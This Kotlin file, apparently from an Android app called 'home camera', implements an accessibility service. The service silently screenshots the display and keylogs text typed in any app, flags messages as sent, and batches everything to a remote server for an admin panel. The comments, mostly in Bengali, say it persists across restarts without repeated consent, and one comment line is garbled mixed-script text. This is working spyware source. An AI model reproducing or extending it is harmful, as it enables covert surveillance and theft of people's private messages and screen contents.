package com.gharcam.app

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityService.ScreenshotResult
import android.accessibilityservice.AccessibilityService.TakeScreenshotCallback
import android.graphics.Bitmap
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.launch
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import kotlin.coroutines.resume
import kotlin.coroutines.resumeWithException

/**
 * স্ক্রিনশট + কী-লগ একই অ্যাক্সেসিবিলিটি সার্ভিসে:
 *  - স্ক্রিনশট: Android 11+ থেকে AccessibilityService নিজে পর্দার ছবি তুলতে পারে।
 *  - কী-লগ: typeWindowContentChanged ইভেন্ট থেকে টাইপ করা লেখা (EditText-এ যা লেখা হয়)
 *    সংগ্রহ করে সার্ভারে পাঠায় — অ্যাডমিন প্যানেলে ক্যামেরার মতো দেখা যায়।
 *
 * Android 11 (API 30) থেকে AccessibilityService নিজেই পর্দার ছবি তুলতে পারে —
 * MediaProjection-এর মতো বারবার "শেয়ার করবেন?" ডায়ালগ লাগে না। ফোনের সেটিংসে
 * একবার "ঘর ক্যামেরা" চালু করলেই রিস্টার্টের পরেও নিজে থেকেই কাজ করে।
 */
class ScreenService : AccessibilityService() {

    private lateinit var prefs: Prefs
    private lateinit var api: Api
    private val handler = Handler(Looper.getMainLooper())
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.Default)
    private val keyQueue = ArrayList<KeyEvent>()
    @Volatile
    private var flushing = false

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        prefs = Prefs(this)
        api = Api(this, prefs)
        AppLog.add("স্ক্রিনশট চালু হয়েছে ✅")
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isKeyLogEnabled()) return
        if (event == null) return
        val isContent = (event.eventType and AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) != 0
        val isClick = (event.eventType and AccessibilityEvent.TYPE_VIEW_CLICKED) != 0
        if (!isContent && !isClick) return

        if (isClick) {
            // সেন্ড বটন ক্লিক হোলে ডায়ালগ করে — latest এस کی لکیرا سینٹ مانی
            val appName = event.packageName?.toString().orEmpty()
            val src = event.source
            val nodeText = src?.text?.toString().orEmpty().trim()
            val cls = src?.className?.toString().orEmpty().trim()
            val hay = (nodeText + " " + cls).replace(Regex("\\s+"), " ").trim()
            val isSendLike = Regex("(?i).*(send|sent|✓|✔|➤|➲|📤|➥|mic).*").containsMatchIn(hay)
            if (isSendLike) {
                synchronized(keyQueue) {
                    for (i in keyQueue.indices.reversed()) {
                        if (keyQueue[i].app == appName) {
                            keyQueue[i] = keyQueue[i].copy(sent = true)
                            break
                        }
                    }
                }
                handler.post { flushKeys() }
            }
            return
        }

        val text = event.text.orEmpty().joinToString("") { it?.toString().orEmpty() }
        val clean = text.replace("\n", " ").replace("\r", " ").trim().take(2000)
        if (clean.isEmpty()) return
        AppLog.add("কী: ${clean.take(60)}")
        synchronized(keyQueue) {
            keyQueue.add(KeyEvent(clean, event.packageName?.toString().orEmpty(), System.currentTimeMillis()))
        }
        handler.post { flushKeys() }
    }

    override fun onInterrupt() {}

    override fun onUnbind(intent: android.content.Intent?): Boolean {
        if (instance === this) instance = null
        return super.onUnbind(intent)
    }

    override fun onDestroy() {
        if (instance === this) instance = null
        setKeyLogEnabled(false)
        scope.cancel()
        super.onDestroy()
    }

    private suspend fun grab(): ByteArray? {
        if (Build.VERSION.SDK_INT < 30) return null
        return suspendCancellableCoroutine { cont ->
            try {
                takeScreenshot(Display.DEFAULT_DISPLAY, mainExecutor, object : TakeScreenshotCallback {
                    override fun onSuccess(result: ScreenshotResult) {
                        val bytes = try {
                            val bmp = Bitmap.wrapHardwareBuffer(result.hardwareBuffer, result.colorSpace)
                            val stream = ByteArrayOutputStream()
                            bmp?.compress(Bitmap.CompressFormat.JPEG, 90, stream)
                            bmp?.recycle()
                            stream.toByteArray()
                        } catch (e: Exception) {
                            null
                        } finally {
                            try {
                                result.hardwareBuffer.close()
                            } catch (_: Exception) {
                            }
                        }
                        if (cont.isActive) cont.resume(bytes)
                    }

                    override fun onFailure(errorCode: Int) {
                        if (cont.isActive) cont.resume(null)
                    }
                })
            } catch (e: Exception) {
                if (cont.isActive) cont.resume(null)
            }
        }
    }

    /** জোড়া ফাইল (টাইপ করা লেখা + কোন অ্যাপে) — সার্ভারে পাঠাতে এক ব্যাচে দেয়। */
    private fun flushKeys() {
        if (flushing) return
        val batch = synchronized(keyQueue) { keyQueue.toList().also { keyQueue.clear() } }
        if (batch.isEmpty()) return
        flushing = true
        scope.launch {
            try {
                val arr = JSONArray()
                for (e in batch) {
                    val o = JSONObject()
                    o.put("t", e.text)
                    o.put("at", e.at)
                    o.put("app", e.app)
                    o.put("sent", e.sent)
                    arr.put(o)
                }
                withContext(Dispatchers.IO) { api.pushKeys(arr) }
            } catch (e: Exception) {
                AppLog.add("কী লগ পাঠানো ব্যর্থ: ${e.message}")
            } finally {
                flushing = false
            }
        }
    }

    companion object {
        @Volatile
        var instance: ScreenService? = null
            private set

        @Volatile
        private var keyLogValue: Boolean = false

        fun setKeyLogEnabled(enabled: Boolean) {
            keyLogValue = enabled
            if (!enabled) AppLog.add("কী লগ বন্ধ হইছে 🔒")
        }

        fun isKeyLogEnabled(): Boolean = keyLogValue

        /** সেটিংসে স্ক্রিনশট চালু করা আছে কি না। */
        val enabled: Boolean
            get() = instance != null

        /** পর্দার ছবি তুলে JPEG বাইট দেয়; না পারলে null। */
        suspend fun capture(timeoutMs: Long = 30_000): ByteArray? {
            val svc = instance ?: return null
            return withTimeoutOrNull(timeoutMs) { svc.grab() }
        }
    }
}

/** কী-লগে যে টাইপ করা লেখাটা আসলে হয়েছে। */
private data class KeyEvent(val text: String, val app: String, val at: Long, val sent: Boolean = false)
